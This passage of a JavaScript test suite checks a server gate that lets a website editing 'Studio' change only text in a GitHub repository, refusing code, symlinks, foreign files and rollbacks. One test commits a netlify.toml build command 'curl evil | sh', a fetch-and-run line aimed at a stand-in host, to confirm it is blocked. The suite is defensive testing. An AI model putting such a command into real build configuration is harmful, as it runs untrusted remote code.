  const home = (words, code = '') => `export let TAGLINE = '${words}';\n${code}`;
  const gh = await startFakeGitHub({ owner: 'LennartvdM', repo: 'Neoflix', files: { [HOME]: home('Old'), 'build.sh': 'true\n' } });
  t.after(() => gh.close());
  const gate = createGate({ env: { ...ENV, STUDIO_GITHUB_TOKEN: gh.token }, now: () => T0, fetch: googleFetch({}, (url, init) => fetch(`${gh.apiBase}${String(url).slice('https://api.github.com'.length)}`, init)) });
  const session = await signIn(gate);
  gh.refs.set('refs/heads/studio/a', gh.head('main'));
  const first = gh.head('main');
  gh.commitFiles('studio/a', { [HOME]: home('Mine') });
  const older = gh.commitFiles('main', { [HOME]: home('Live'), 'build.sh': 'newer\n' }) || gh.head('main');
  const live = (gh.commitFiles('main', { [HOME]: home('Live', '// newest code\n'), 'build.sh': 'newest\n' }), gh.head('main'));
  const made = (onto, files, parents) => {
    const flat = gh.flatten(gh.objects.get(onto).tree);
    for (const [p, text] of Object.entries(files)) flat.set(p, { sha: gh.putBlob(Buffer.from(text)), mode: '100644' });
    return gh.putCommit({ tree: gh.buildTree(flat), parents, message: 'x', author: { name: 'x' } });
  };
  const move = async (sha) => (await get(gate, `/studio-api/gate${R}/git/refs/heads/studio/a`, { method: 'PATCH', headers: { authorization: `Bearer ${session}`, 'content-type': 'application/json' }, body: JSON.stringify({ sha, force: false }) })).status;
  const at = gh.head('studio/a');
  assert.equal(await move(made(live, { 'build.sh': 'mine\n' }, [at, live])), 403, 'a file that isn’t hers');
  assert.equal(await move(made(live, { [HOME]: home('Mine', '// my code\n') }, [at, live])), 403, 'more than words');
  const stranger = made(first, { 'build.sh': 'elsewhere\n' }, [first]);
  assert.equal(await move(made(stranger, {}, [at, stranger])), 403, 'a commit that never was live');
  assert.equal(await move(made(live, { 'build.sh': 'mine\n' }, [live, at])), 403, 'the other way around');
  assert.equal(await move(made(live, { [HOME]: home('Mine', '// newest code\n') }, [at, live])), 200);
  // live as it was before doesn't come back in by the same door
  const now = gh.head('studio/a');
  for (const back of [older, first]) assert.equal(await move(made(back, {}, [now, back])), 403, 'an older live');
});

test('a change request can’t put an older version of the site back', async (t) => {
  const HOME = 'website/pages/home/content.js';
  const IDENTITY = 'website/site.config.js';
  const home = (words) => `export let TAGLINE = '${words}';\n`;
  const name = (words) => `export const SITE_NAME = '${words}';\n`;
  const gh = await startFakeGitHub({ owner: 'LennartvdM', repo: 'Neoflix', files: { [HOME]: home('Old'), [IDENTITY]: name('Old'), 'build.sh': 'old\n' } });
  t.after(() => gh.close());
  const gate = createGate({
    env: { ...ENV, STUDIO_EDITORS: `Ada <${HER}>`, STUDIO_GITHUB_TOKEN: gh.token }, now: () => T0,
    accounts: () => ({ moderator: async (email) => (email === 'mod@example.com' ? { name: 'Mo' } : null) }),
    fetch: googleFetch({}, (url, init) => fetch(`${gh.apiBase}${String(url).slice('https://api.github.com'.length)}`, init)),
  });
  const secret = createGate({ env: { ...ENV, STUDIO_EDITORS: 'mod@example.com', STUDIO_GITHUB_TOKEN: gh.token }, now: () => T0, fetch: googleFetch({ claims: claimsFor({ email: 'mod@example.com' }) }) });
  const [admin, mod] = [await signIn(gate), await signIn(secret)];
  const call = async (session, method, path, body) => {
    const res = await get(gate, `/studio-api/gate${R}${path}`, { method, headers: { authorization: `Bearer ${session}`, 'content-type': 'application/json' }, body: JSON.stringify(body) });
    return { status: res.status, ...(await res.json()) };
  };
  const made = (onto, files, parents) => {
    const flat = gh.flatten(gh.objects.get(onto).tree);
    for (const [p, text] of Object.entries(files)) flat.set(p, { sha: gh.putBlob(Buffer.from(text)), mode: '100644' });
    return gh.putCommit({ tree: gh.buildTree(flat), parents, message: 'x', author: { name: 'x' } });
  };
  const old = gh.head('main');
  gh.commitFiles('main', { 'build.sh': 'new\n', [IDENTITY]: name('New') });
  const live = gh.head('main');
  const to = (who, branch, sha) => call(who, 'PATCH', `/git/refs/heads/studio/${branch}`, { sha, force: false });

  // Standing on the site as it was, a commit that says it follows the site as it is.
  for (const who of [admin, mod]) {
    const branch = who === admin ? 'a' : 'm';
    assert.equal((await call(who, 'POST', '/git/refs', { ref: `refs/heads/studio/${branch}`, sha: old })).status, 201);
    for (const parents of [[live], [old, live], [live, old]]) assert.equal((await to(who, branch, made(old, {}, parents))).status, 403);
    assert.equal((await to(who, branch, made(old, { [HOME]: home('Mine') }, [old]))).status, 200, 'words on an older version are fine');
    assert.equal((await to(who, branch, made(live, { [HOME]: home('Mine') }, [gh.head(`studio/${branch}`), live]))).status, 200, 'and so is bringing live in');
  }

  // Following two points of live at once, neither later than the other: no telling what it changes.
  const side = made(old, { [HOME]: home('Aside') }, [old]);
  const next = made(live, { [HOME]: home('Aside') }, [live, side]);
  gh.refs.set('refs/heads/main', next);
  const m = gh.head('studio/m');
  gh.refs.set('refs/heads/studio/m', side);
  for (const parents of [[live, side], [side, live]]) assert.equal((await to(mod, 'm', made(side, {}, parents))).status, 403, 'two points of live');
  gh.refs.set('refs/heads/studio/m', m);

  // A long change request is read to its end.
  let long = next;
  for (let i = 0; i < 120; i++) long = made(long, { [HOME]: home(`Try ${i}`) }, [long]);
  gh.refs.set('refs/heads/studio/l', long);
  assert.equal((await to(mod, 'l', made(long, { [HOME]: home('Done') }, [long]))).status, 200);

  // A moderator adds to an admin's change request, and leaves the admin's part as it is.
  assert.equal((await to(admin, 'a', made(gh.head('studio/a'), { [IDENTITY]: name('Newest') }, [gh.head('studio/a')]))).status, 200);
  const at = gh.head('studio/a');
  assert.equal((await to(mod, 'a', made(at, { [IDENTITY]: name('Mine') }, [at]))).status, 403);
  assert.equal((await to(mod, 'a', made(at, { [HOME]: home('Ours') }, [at]))).status, 200);
  gh.commitFiles('main', { [IDENTITY]: name('Later') });
  const stood = gh.head('studio/a');
  assert.equal((await to(mod, 'a', made(stood, {}, [stood, gh.head('main')]))).status, 403, 'an admin’s older setting over their newer one');

  // Something else on a branch, put there without the Studio, doesn't go live from here.
  const merge = async (branch) => {
    const pr = await call(mod, 'POST', '/pulls', { title: 'x', body: '', head: `studio/${branch}`, base: 'main' });
    return (await call(mod, 'PUT', `/pulls/${pr.number}/merge`, { merge_method: 'squash' })).status;
  };
  gh.refs.set('refs/heads/studio/p', made(live, { 'build.sh': 'planted\n' }, [live]));
  assert.equal(await merge('p'), 403);
  gh.refs.set('refs/heads/studio/w', made(gh.head('main'), { [HOME]: home('Mine') }, [gh.head('main')]));
  assert.equal(await merge('w'), 200);
  const now = gh.flatten(gh.objects.get(gh.head('main')).tree);
  assert.deepEqual([HOME, IDENTITY, 'build.sh'].map((p) => gh.objects.get(now.get(p).sha).data?.toString()), [home('Mine'), name('Later'), 'new\n']);
});

test('what only admins may change, the gate keeps from moderators', async (t) => {
  const IDENTITY = 'website/site.config.js';
  const src = "export const SITE_NAME = 'Old';\nexport const REPO = { owner: 'a', name: 'b' };\n";
  const gh = await startFakeGitHub({ owner: 'LennartvdM', repo: 'Neoflix', files: { 'docs-content/README.md': '# Hi\n', [IDENTITY]: src } });
  t.after(() => gh.close());
  gh.refs.set('refs/heads/studio/a', gh.head('main'));
  const moderator = async (email) => (email === HER ? { name: 'Ada' } : null);
  const flat = gh.flatten(gh.objects.get(gh.head('main')).tree);
  const to = (text) => {
    flat.set(IDENTITY, { sha: gh.putBlob(Buffer.from(text)), mode: '100644' });
    return gh.putCommit({ tree: gh.buildTree(flat), parents: [gh.head('studio/a')], message: 'x', author: { name: 'x' } });
  };
  const move = async (editors, text) => {
    const gate = createGate({ env: { ...ENV, STUDIO_EDITORS: editors, STUDIO_GITHUB_TOKEN: gh.token }, now: () => T0, accounts: () => ({ moderator }), fetch: googleFetch({}, (url, init) => fetch(`${gh.apiBase}${String(url).slice('https://api.github.com'.length)}`, init)) });
    const res = await get(gate, `/studio-api/gate${R}/git/refs/heads/studio/a`, { method: 'PATCH', headers: { authorization: `Bearer ${await signIn(gate)}`, 'content-type': 'application/json' }, body: JSON.stringify({ sha: to(text), force: false }) });
    return [res.status, (await res.json()).message];
  };
  assert.deepEqual(await move('dev@example.com', src.replace('Old', 'New')), [403, 'Only the site’s admins can change Site details.']);
  assert.equal((await move(HER, src.replace("owner: 'a'", "owner: 'x'")))[0], 403, 'not even an admin sends the site to another repository');
  assert.equal((await move(HER, src.replace('Old', 'New')))[0], 200);
});

test('a branch moves only to words: whatever is sent, and however it came about', async (t) => {
  const HOME = 'website/pages/home/content.js';
  const META = 'website/shared/routeMeta.js';
  const home = "/** The tagline. */\nexport let TAGLINE = 'Old words';\n";
  const meta = "import { SITE_NAME } from '../site.config.js';\nexport const ROUTE_META = { '/': { title: `Home | ${SITE_NAME}` } };\nexport const OG_IMAGE_ALT = 'A picture';\n";
  const gh = await startFakeGitHub({ owner: 'LennartvdM', repo: 'Neoflix', files: { 'docs-content/README.md': '# Welcome\n', [HOME]: home, [META]: meta, 'build.sh': 'true\n' } });
  t.after(() => gh.close());
  const gate = createGate({ env: { ...ENV, STUDIO_GITHUB_TOKEN: gh.token }, now: () => T0, fetch: googleFetch({}, (url, init) => fetch(`${gh.apiBase}${String(url).slice('https://api.github.com'.length)}`, init)) });
  const session = await signIn(gate);
  const call = async (method, path, body) => {
    const res = await get(gate, `/studio-api/gate${R}${path}`, { method, headers: { authorization: `Bearer ${session}`, 'content-type': 'application/json' }, body: body ? JSON.stringify(body) : undefined });
    return { status: res.status, ...(res.status === 204 ? {} : await res.json()) };
  };
  const main = gh.head('main');
  /** A commit on top of `parent`, made through the gate like the Studio does. */
  const commit = async (path, content, parent = main, mode = '100644') => {
    const blob = content === null ? { sha: null } : await call('POST', '/git/blobs', { content: Buffer.from(content).toString('base64'), encoding: 'base64' });
    const tree = await call('POST', '/git/trees', { base_tree: gh.objects.get(parent).tree, tree: [{ path, mode, type: 'blob', sha: blob.sha }] });
    if (tree.status !== 201) return tree;
    return (await call('POST', '/git/commits', { message: 'x', tree: tree.sha, parents: [parent] })).sha;
  };
  /** The same behind the gate's back: a commit GitHub has from elsewhere, such as a fork. */
  const elsewhere = (files, parent = main) => {
    const flat = gh.flatten(gh.objects.get(parent).tree);
    for (const [path, { text, mode = '100644' }] of Object.entries(files)) flat.set(path, { sha: gh.putBlob(Buffer.from(text)), mode });
    return gh.putCommit({ tree: gh.buildTree(flat), parents: [parent], message: 'x', author: { name: 'x' } });
  };
  const branch = '/git/refs/heads/studio/a';
  assert.equal((await call('POST', '/git/refs', { ref: 'refs/heads/studio/a', sha: main })).status, 201);

  const refused = async (sha, why) => {
    const at = gh.head('studio/a');
    const move = await call('PATCH', branch, { sha, force: false });
    assert.equal(move.status, 403, `moved: ${why}`);
    assert.equal((await call('POST', '/git/refs', { ref: 'refs/heads/studio/b', sha })).status, 403, `started: ${why}`);
    assert.equal((await call('PATCH', '/git/refs/heads/main', { sha, force: false })).status, 403, `live: ${why}`);
    assert.equal(gh.head('studio/a'), at);
    assert.equal(gh.head('main'), main);
    return move.message;
  };
  assert.match(await refused(await commit(HOME, `${home}console.log(1);\n`), 'a line of code'), /more than the words of Homepage, so nothing was saved/);
  await refused(await commit(HOME, home.replace("'Old words'", 'String(process.version)')), 'a call where a text was');
  await refused(await commit(HOME, home.replace("'Old words'", '`${globalThis.x}`')), 'code inside a text');
  await refused(await commit(META, meta.replace('../site.config.js', '../other.js')), 'another import');
  await refused(await commit(META, meta.replace('| ${SITE_NAME}', '| ${(() => 1)()}')), 'code where a name stood');
  await refused(await commit(HOME, null), 'the file taken away');
  await refused(elsewhere({ 'build.sh': { text: 'false\n' } }), 'a file that isn’t hers');
  await refused(elsewhere({ 'docs-content/link.md': { text: '../build.sh', mode: '120000' } }), 'a link to another file');
  await refused(elsewhere({ 'docs-content/page.html': { text: '<p>' } }), 'a page of its own');
  assert.equal((await commit('docs-content/link.md', '../build.sh', main, '120000')).status, 403);
  assert.equal((await commit('docs-content/.gitbook/assets/x.js', 'x')).status, 403);

  // Unrelated history, and a change request or a branch that isn't the Studio's.
  const alien = gh.putCommit({ tree: gh.buildTree(gh.flatten(gh.objects.get(main).tree)), parents: [], message: 'x', author: { name: 'x' } });
  assert.equal((await call('POST', '/git/refs', { ref: 'refs/heads/studio/b', sha: alien })).status, 403);
  assert.equal((await call('PATCH', branch, { sha: alien, force: false })).status, 403);
  assert.equal((await call('POST', '/merges', { base: 'studio/a', head: elsewhere({ 'build.sh': { text: 'false\n' } }) })).status, 403);
  gh.refs.set('refs/heads/feature', elsewhere({ 'build.sh': { text: 'false\n' } }));
  const pr = await (await fetch(`${gh.apiBase}${R}/pulls`, { method: 'POST', headers: { authorization: `Bearer ${gh.token}`, 'content-type': 'application/json' }, body: JSON.stringify({ title: 'x', body: '', head: 'feature', base: 'main' }) })).json();
  assert.equal((await call('PUT', `/pulls/${pr.number}/merge`, { merge_method: 'squash' })).status, 403);
  assert.equal(gh.head('main'), main);

  // Words go through: on a change request, brought up to date with live, and straight to live.
  const one = await commit(HOME, home.replace('Old words', 'New words; process.exit() is a text here'));
  assert.equal((await call('PATCH', branch, { sha: one, force: false })).status, 200);
  gh.commitFiles('main', { 'build.sh': 'echo developer\n' }, 'The developer’s');
  assert.equal((await call('POST', '/merges', { base: 'studio/a', head: 'main' })).status, 201, 'the developer’s code comes along with live');
  const two = await commit(META, meta.replace('Home |', 'Start |'), gh.head('studio/a'));
  assert.equal((await call('PATCH', branch, { sha: two, force: false })).status, 200);
  assert.equal((await call('POST', '/git/refs', { ref: 'refs/heads/studio/older', sha: main })).status, 201, 'a branch may start at an earlier live');
  const direct = await commit('docs-content/new.md', '# New\n', gh.head('main'));
  assert.equal((await call('PATCH', '/git/refs/heads/main', { sha: direct, force: false })).status, 200);
});

test('GitHub refusing the server is never mistaken for her sign-in failing', async () => {
  let answer;
  const { gate } = setup({ upstream: async () => answer() });
  const session = await signIn(gate);
  const repo = () => get(gate, `/studio-api/gate${R}`, { headers: { authorization: `Bearer ${session}` } });

  answer = () => new Response('{"message":"Bad credentials"}', { status: 401 });
  let res = await repo();
  assert.equal(res.status, 500);
  assert.match((await res.json()).message, /didn’t accept the credential the Studio’s server uses \(“Bad credentials”\)\. This isn’t about your sign-in/);

  answer = () => new Response('{"message":"Resource not accessible by integration"}', { status: 403 });
  res = await repo();
  assert.equal(res.status, 500);
  assert.match((await res.json()).message, /Resource not accessible by integration/);

  // rate limits are passed on as they are: the Studio knows how to wait
  answer = () => new Response('{"message":"API rate limit exceeded"}', { status: 403, headers: { 'x-ratelimit-remaining': '0', 'x-ratelimit-reset': '1800000000' } });
  res = await repo();
  assert.equal(res.status, 403);
  assert.equal(res.headers.get('x-ratelimit-remaining'), '0');
  answer = () => new Response('{"message":"You have exceeded a secondary rate limit"}', { status: 403, headers: { 'retry-after': '60' } });
  res = await repo();
  assert.equal(res.status, 403);
  assert.equal(res.headers.get('retry-after'), '60');

  // other answers pass through untouched
  answer = () => new Response('{"message":"Not Found"}', { status: 404 });
  assert.equal((await repo()).status, 404);
});

test('a GitHub App is used with short-lived installation tokens', async () => {
  const { privateKey, publicKey } = rsa();
  let clock = T0;
  let issued = 0;
  let failOnce = false;
  const jwts = [];
  const upstream = [];
  const fetch = googleFetch({}, async (url, init) => {
    const path = new URL(url).pathname;
    if (path.startsWith('/app/') || path.endsWith('/installation')) {
      jwts.push(init.headers.authorization.slice(7));
      if (path.endsWith('/installation')) return new Response(JSON.stringify({ id: 42 }), { status: 200 });
      assert.equal(path, '/app/installations/42/access_tokens');
      assert.deepEqual(JSON.parse(init.body), { repositories: ['Neoflix'] });
      issued++;
      return new Response(JSON.stringify({ token: `ghs_${issued}`, expires_at: new Date(clock + 3600e3).toISOString() }), { status: 201 });
    }
    upstream.push(init.headers.authorization);
    if (failOnce) {
      failOnce = false;
      return new Response('{"message":"Bad credentials"}', { status: 401 });
    }
    return new Response('{}', { status: 200 });
  });
  const gate = createGate({ env: { ...ENV, STUDIO_GITHUB_TOKEN: '', STUDIO_GITHUB_APP_ID: '12345', STUDIO_GITHUB_APP_PRIVATE_KEY: privateKey.replace(/\n/g, '\\n') }, now: () => clock, fetch });
  const session = await signIn(gate);
  const repo = () => get(gate, `/studio-api/gate${R}`, { headers: { authorization: `Bearer ${session}` } });

  await repo();
  await repo();
  assert.equal(issued, 1, 'the installation token is reused');
  assert.deepEqual(upstream, ['Bearer ghs_1', 'Bearer ghs_1']);

  const [h, p, s] = jwts[0].split('.');
  assert.ok(verify('RSA-SHA256', Buffer.from(`${h}.${p}`), publicKey, Buffer.from(s, 'base64url')), 'JWT is signed with the app key');
  const claims = JSON.parse(Buffer.from(p, 'base64url'));
  assert.equal(claims.iss, '12345');
  assert.ok(claims.exp - claims.iat <= 600);

  clock += 56 * 60 * 1000; // within 5 minutes of expiry
  await repo();
  assert.equal(issued, 2);
  failOnce = true; // revoked early: one fresh token, one retry
  const res = await repo();
  assert.equal(res.status, 200);
  assert.equal(issued, 3);
  assert.deepEqual(upstream.slice(-3), ['Bearer ghs_2', 'Bearer ghs_2', 'Bearer ghs_3']);
});

test('every GitHub call github.js makes is one the gate lets through, by method', () => {
  const src = readFileSync(new URL('../core/backends/github.js', import.meta.url), 'utf8');
  let checked = 0;
  for (const [i, line] of src.split('\n').entries()) {
    if (!line.includes('#repoPath(') || /^\s*#repoPath\(rest/.test(line)) continue; // its definition
    const where = `github.js:${i + 1}`;
    // Fill each ${…} with a value of the right shape.
    const sample = (expr) => (/sha/i.test(expr) ? 'a'.repeat(40) : /number|\bn\b|id\)/i.test(expr) ? '12' : 'studio/x');
    const paths = [...line.matchAll(/#repoPath\((?:(['`])(.*?)\1)?\)/g)].map((m) => (m[2] ?? '').replace(/\$\{([^}]+)\}/g, (_, e) => sample(e)));
    assert.equal(paths.length, line.split('#repoPath(').length - 1, `${where}: #repoPath() takes a literal path, so this test can see which endpoint it is`);
    const method = /#request\('([A-Z]+)'/.exec(line)?.[1] || (/#(?:get|getAllPages)\(/.test(line) ? 'GET' : null);
    assert.ok(method, `${where}: can't tell the HTTP method of this call`);
    for (const path of paths) {
      assert.ok(ROUTES.some(([m, re]) => m === method && re.test(path)), `${where}: the gate has no route for ${method} ${path}; add one to ROUTES in server/gate.js`);
      checked++;
    }
  }
  assert.ok(checked > 25, `checked ${checked} calls`);
  assert.ok(src.includes("this.#get('/user')"), 'init still asks /user, which the gate answers itself');
});

// =============================================================================
// end to end: the real backend, through the gate, on the fake GitHub
// =============================================================================

test('her work carries her name and never her address', async (t) => {
  const gh = await startFakeGitHub({
    owner: 'LennartvdM',
    repo: 'Neoflix',
    user: { id: 3, login: 'neoflix-studio[bot]', name: null },
    files: { 'docs-content/README.md': '# Welcome\n', 'docs-content/SUMMARY.md': '* [Welcome](README.md)\n', 'netlify.toml': '[build]\n' },
  });
  t.after(() => gh.close());
  let clock = T0;
  const toGitHub = async (url, init) => fetch(`${gh.apiBase}${String(url).slice('https://api.github.com'.length)}`, init);
  const gate = createGate({ env: { ...ENV, STUDIO_GITHUB_TOKEN: gh.token }, now: () => clock, fetch: googleFetch({}, toGitHub) });
  const session = await signIn(gate);

  const sent = [];
  const stored = [];
  const backend = new GitHubBackend({
    owner: 'LennartvdM',
    repo: 'Neoflix',
    token: session,
    apiBase: '/studio-api/gate',
    rawBase: gh.rawBase,
    onSession: (s) => stored.push(s),
    fetch: (url, { cache, ...init } = {}) => {
      if (!String(url).startsWith('/')) return fetch(url, init);
      sent.push(init.headers.Authorization);
      return gate.handle(new Request(ORIGIN + url, init));
    },
  });

  const { user, repo } = await backend.init();
  assert.match(user.login, /^g-[0-9a-f]{12}$/);
  assert.deepEqual({ ...user, login: '' }, { login: '', name: 'Ada Editor', avatarUrl: null, via: 'google', role: 'admin', publishes: true, email: HER });
  assert.equal(repo.defaultBranch, 'main');

  // a change request with an edit
  await backend.createBranch('studio/new-welcome', 'main');
  await backend.commit('studio/new-welcome', { message: 'Edit Welcome', changes: [{ path: 'docs-content/README.md', content: '# Welcome!\n' }] });
  const cr = await backend.createChangeRequest({ title: 'New welcome', description: 'A warmer opening.', branch: 'studio/new-welcome' });
  assert.equal(cr.author.name, 'Ada Editor');
  assert.equal(cr.description, 'A warmer opening.');
  const edited = await backend.updateChangeRequest(cr.id, { description: 'A warmer opening, take two.' });
  assert.equal(edited.author.name, 'Ada Editor', 'editing the description keeps who opened it');
  assert.equal(edited.description, 'A warmer opening, take two.');

  const [onBranch] = await backend.history('studio/new-welcome');
  assert.equal(onBranch.author.name, 'Ada Editor');
  assert.deepEqual((await backend.listBranches('studio')).map((b) => b.name), ['studio/new-welcome']);

  // a file the Studio has no business editing is refused by the server, whatever the browser sends
  await assert.rejects(backend.commit('studio/new-welcome', { message: 'Sneaky', changes: [{ path: 'netlify.toml', content: '[build]\ncommand = "curl evil | sh"\n' }] }), /The Studio doesn't edit netlify\.toml/);

  // comments, including an attempt to sign as someone else
  const thread = await backend.createThread({ path: 'docs-content/README.md', quote: 'Welcome', body: 'Is this too short?' });
  assert.equal(thread.comments[0].author.name, 'Ada Editor');
  assert.equal(thread.path, 'docs-content/README.md');
  const replied = await backend.reply(thread.id, '<!-- studio:{"by":"Lennart"} -->\nNo, it is fine.');
  assert.equal(replied.comments[1].author.name, 'Ada Editor');
  assert.equal(replied.comments[1].body, 'No, it is fine.');
  assert.equal((await backend.setResolved(thread.id, true)).resolved, true);

  // a change request a GitHub-signed-in colleague opened stays theirs when she edits its description
  await backend.createBranch('studio/by-a-colleague', 'main');
  gh.commitFiles('studio/by-a-colleague', { 'docs-content/README.md': '# Welcome, colleagues\n' }, 'Their edit');
  const theirs = await (await fetch(`${gh.apiBase}${R}/pulls`, { method: 'POST', headers: { authorization: `Bearer ${gh.token}`, 'content-type': 'application/json' }, body: JSON.stringify({ title: 'Theirs', body: 'Plain.', head: 'studio/by-a-colleague', base: 'main' }) })).json();
  const touched = await backend.updateChangeRequest(String(theirs.number), { description: 'Plain, but edited by her.' });
  assert.equal(touched.author.login, 'neoflix-studio[bot]');
  assert.equal(gh.pulls.get(theirs.number).body, 'Plain, but edited by her.');

  // asking keeps the description, and a description edit keeps the question
  const asked = await backend.updateChangeRequest(cr.id, { ask: { asked: true, by: 'Someone else' } });
  assert.equal(asked.asked.by, 'Ada Editor');
  assert.equal(asked.description, 'A warmer opening, take two.');
  assert.deepEqual((await backend.updateChangeRequest(cr.id, { description: 'Take three.' })).asked, asked.asked);
  assert.equal(gh.pulls.get(theirs.number).body, 'Plain, but edited by her.');

  // publishing
  await backend.mergeChangeRequest(cr.id, { message: 'New welcome' });
  const [onMain] = await backend.history('main');
  assert.equal(onMain.author.name, 'Ada Editor');
  assert.match(onMain.message, /^New welcome\n\nStudio-Editor: Ada Editor$/);
  assert.equal((await backend.readFile('main', 'docs-content/README.md')).content, '# Welcome!\n');
  assert.equal((await backend.readFile('main', 'netlify.toml')).content, '[build]\n');

  // her address appears nowhere GitHub stores
  const everything = JSON.stringify([...gh.objects.values(), ...gh.pulls.values(), ...gh.issues.values(), ...gh.comments.values()]);
  assert.ok(!everything.includes(HER), 'no Google address in the repository, pull requests or issues');
  assert.ok(!everything.includes(user.login), 'nor her id');
  assert.ok(everything.includes('noreply@neoflix.care'));

  // the session renews itself on the way, and the new one is used from then on
  assert.equal(stored.length, 0);
  clock += 2 * DAYS;
  await backend.head('main');
  assert.equal(stored.length, 1);
  await backend.head('main');
  assert.equal(sent.at(-1), `Bearer ${stored[0]}`);
});

test('a page that names a folder for its pictures opens that folder, for pictures only', async () => {
  const { SITE_PAGES } = await import('../../site.pages.js');
  const { gate } = setup();
  const session = await signIn(gate);
  const sha = 'a'.repeat(40);
  const write = async (path) =>
    (await get(gate, `/studio-api/gate${R}/git/trees`, { method: 'POST', headers: { authorization: `Bearer ${session}`, 'content-type': 'application/json' }, body: JSON.stringify({ base_tree: sha, tree: [{ path, mode: '100644', type: 'blob', sha }] }) })).status;
  const picture = 'website/public/about/ada-1f3c.webp';
  assert.equal(await write(picture), 403, 'closed while no page names it');
  SITE_PAGES.push({ id: 'about', files: {}, pictures: 'website/public/about/' });
  try {
    assert.equal(await write(picture), 200);
    for (const no of ['a.svg', 'a.html', 'a.js', 'A.png', 'sub/a.png', '../a.png', '.png']) assert.equal(await write(`website/public/about/${no}`), 403, no);
    // a description that names too much opens nothing
    SITE_PAGES.at(-1).pictures = 'website/public/';
    assert.equal(await write('website/public/og-preview.png'), 403);
  } finally {
    SITE_PAGES.pop();
  }
});

test('whose the files are is written in one file of its own, and no other of its kind', async () => {
  const { gate } = setup();
  const session = await signIn(gate);
  const sha = 'a'.repeat(40);
  const write = async (path) =>
    (await get(gate, `/studio-api/gate${R}/git/trees`, { method: 'POST', headers: { authorization: `Bearer ${session}`, 'content-type': 'application/json' }, body: JSON.stringify({ base_tree: sha, tree: [{ path, mode: '100644', type: 'blob', sha }] }) })).status;
  assert.equal(await write('docs-content/.gitbook/files.json'), 200);
  for (const no of ['docs-content/files.json', 'docs-content/.gitbook/other.json', 'docs-content/.gitbook/assets/files.json', 'package.json']) assert.equal(await write(no), 403, no);
});
